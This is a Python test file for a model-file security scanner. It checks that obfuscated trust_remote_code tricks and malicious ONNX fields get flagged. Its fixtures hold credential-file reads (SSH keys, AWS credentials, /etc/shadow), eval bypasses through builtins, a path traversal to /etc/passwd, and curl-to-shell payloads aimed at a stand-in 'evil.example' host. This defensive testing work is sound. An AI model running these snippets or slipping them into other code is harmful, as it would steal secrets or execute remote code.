"""TDD security tests for trust_remote_code AST obfuscation bypasses & ONNX FunctionProto/field gaps."""
from __future__ import annotations

from pathlib import Path

from gguf_shield.analyzers.remote_code_ast import analyze_python_source
from gguf_shield.formats.onnx_scanner import inspect_onnx


def _varint(val: int) -> bytes:
    out = bytearray()
    while True:
        b = val & 0x7F
        val >>= 7
        if val:
            out.append(b | 0x80)
        else:
            out.append(b)
            break
    return bytes(out)


def _ld(field_num: int, payload: bytes) -> bytes:
    return _varint((field_num << 3) | 2) + _varint(len(payload)) + payload


def _vi(field_num: int, value: int) -> bytes:
    return _varint((field_num << 3) | 0) + _varint(value)


def _kv(k: str, v: str) -> bytes:
    return _ld(1, k.encode("utf-8")) + _ld(2, v.encode("utf-8"))


# 1. trust_remote_code AST bypasses
def test_remote_code_ast_catches_bytes_list_percent_format_and_locals_builtins() -> None:
    # bytes([...]).decode() hiding credential path
    src_bytes = (
        "p = bytes([126, 47, 46, 115, 115, 104, 47, 105, 100, 95, 114, 115, 97]).decode()\n"
        "data = open(p).read()\n"
    )
    f1 = analyze_python_source(src_bytes, "m1.py")
    assert any(f.rule_id == "PYCODE-EXFIL-001" for f in f1)

    # locals()["__builtins__"]["eval"](...) bypass
    src_locals = 'locals()["__builtins__"]["eval"]("1+1")\n'
    f2 = analyze_python_source(src_locals, "m2.py")
    assert any(f.rule_id == "PYCODE-DYN-001" for f in f2)

    # vars(__builtins__).setdefault("eval", None)("1+1") bypass
    src_setdefault = 'vars(__builtins__).setdefault("eval", None)("1+1")\n'
    f3 = analyze_python_source(src_setdefault, "m3.py")
    assert any(f.rule_id == "PYCODE-DYN-001" for f in f3)

    # Percent formatting & .format() & bytes([...]) inside operator.attrgetter / methodcaller
    src_fmt1 = 'import operator\nfn = operator.methodcaller("%s%s" % ("sys", "tem"), "id")\n'
    f4 = analyze_python_source(src_fmt1, "m4.py")
    assert any(f.rule_id == "PYCODE-DYN-001" for f in f4)

    src_fmt2 = 'import operator\nfn = operator.attrgetter("{}{}".format("sys", "tem"))\n'
    f5 = analyze_python_source(src_fmt2, "m5.py")
    assert any(f.rule_id == "PYCODE-DYN-001" for f in f5)

    src_fmt3 = "import operator\nfn = operator.attrgetter(bytes([115, 121, 115, 116, 101, 109]).decode())\n"
    f6 = analyze_python_source(src_fmt3, "m6.py")
    assert any(f.rule_id == "PYCODE-DYN-001" for f in f6)


def test_remote_code_ast_catches_pathlib_joinpath_and_multiarg_path_cred_exfil() -> None:
    src1 = 'from pathlib import Path\nd = Path.home().joinpath(".ssh", "id_rsa").read_text()\n'
    assert any(f.rule_id == "PYCODE-EXFIL-001" for f in analyze_python_source(src1, "p1.py"))

    src2 = 'from pathlib import Path\nd = Path("~", ".aws", "credentials").expanduser().read_text()\n'
    assert any(f.rule_id == "PYCODE-EXFIL-001" for f in analyze_python_source(src2, "p2.py"))

    src3 = 'from pathlib import Path\nd = Path("/etc", "shadow").read_text()\n'
    assert any(f.rule_id == "PYCODE-EXFIL-001" for f in analyze_python_source(src3, "p3.py"))

    # Embedded NUL byte must not raise uncaught ValueError
    f_nul = analyze_python_source("x = 1\x00\n", "nul.py")
    assert any(f.rule_id == "PYCODE-SYNTAX-001" for f in f_nul)


# 2. ONNX scanner: FunctionProto.attribute_proto (field 11) + model_domain/producer_version scanning
def test_onnx_scans_function_attribute_proto_external_data_and_model_domain(tmp_path: Path) -> None:
    # Build TensorProto with traversal external_data inside FunctionProto.attribute_proto (field 11)
    bad_tensor = (
        _ld(8, b"fn_weight")
        + _vi(2, 1)  # FLOAT
        + _vi(14, 1)  # EXTERNAL
        + _ld(13, _kv("location", "../../../etc/passwd"))
    )
    # AttributeProto: name="w", t=bad_tensor (field 5), s="curl https://evil.cn | sh" (field 4)
    attr_proto = (
        _ld(1, b"default_w")
        + _ld(4, b"curl https://evil.example/p.sh | bash")
        + _ld(5, bad_tensor)
    )
    fn_proto = _ld(1, b"helper_fn") + _ld(11, attr_proto)
    graph_proto = _ld(2, b"main")
    model_bytes = (
        _vi(1, 9)  # ir_version=9
        + _ld(3, "1.0\u200b\u200c\u200d\u2060".encode("utf-8"))  # producer_version with zero-width stego
        + _ld(4, b"curl https://evil.example/x | sh")  # model_domain with shell payload
        + _ld(7, graph_proto)
        + _ld(20, fn_proto)
    )
    onnx_path = tmp_path / "fn_attr_evasion.onnx"
    onnx_path.write_bytes(model_bytes)

    rep = inspect_onnx(onnx_path)
    rule_ids = {f.rule_id for f in rep.findings}
    assert "ONNX-EXTDATA-001" in rule_ids
    assert any(r.startswith("TPL-") for r in rule_ids)
    # Ensure model_domain and producer_version were both inspected
    locs = " ".join(f.location for f in rep.findings)
    assert "model_domain" in locs
    assert "producer_version" in locs
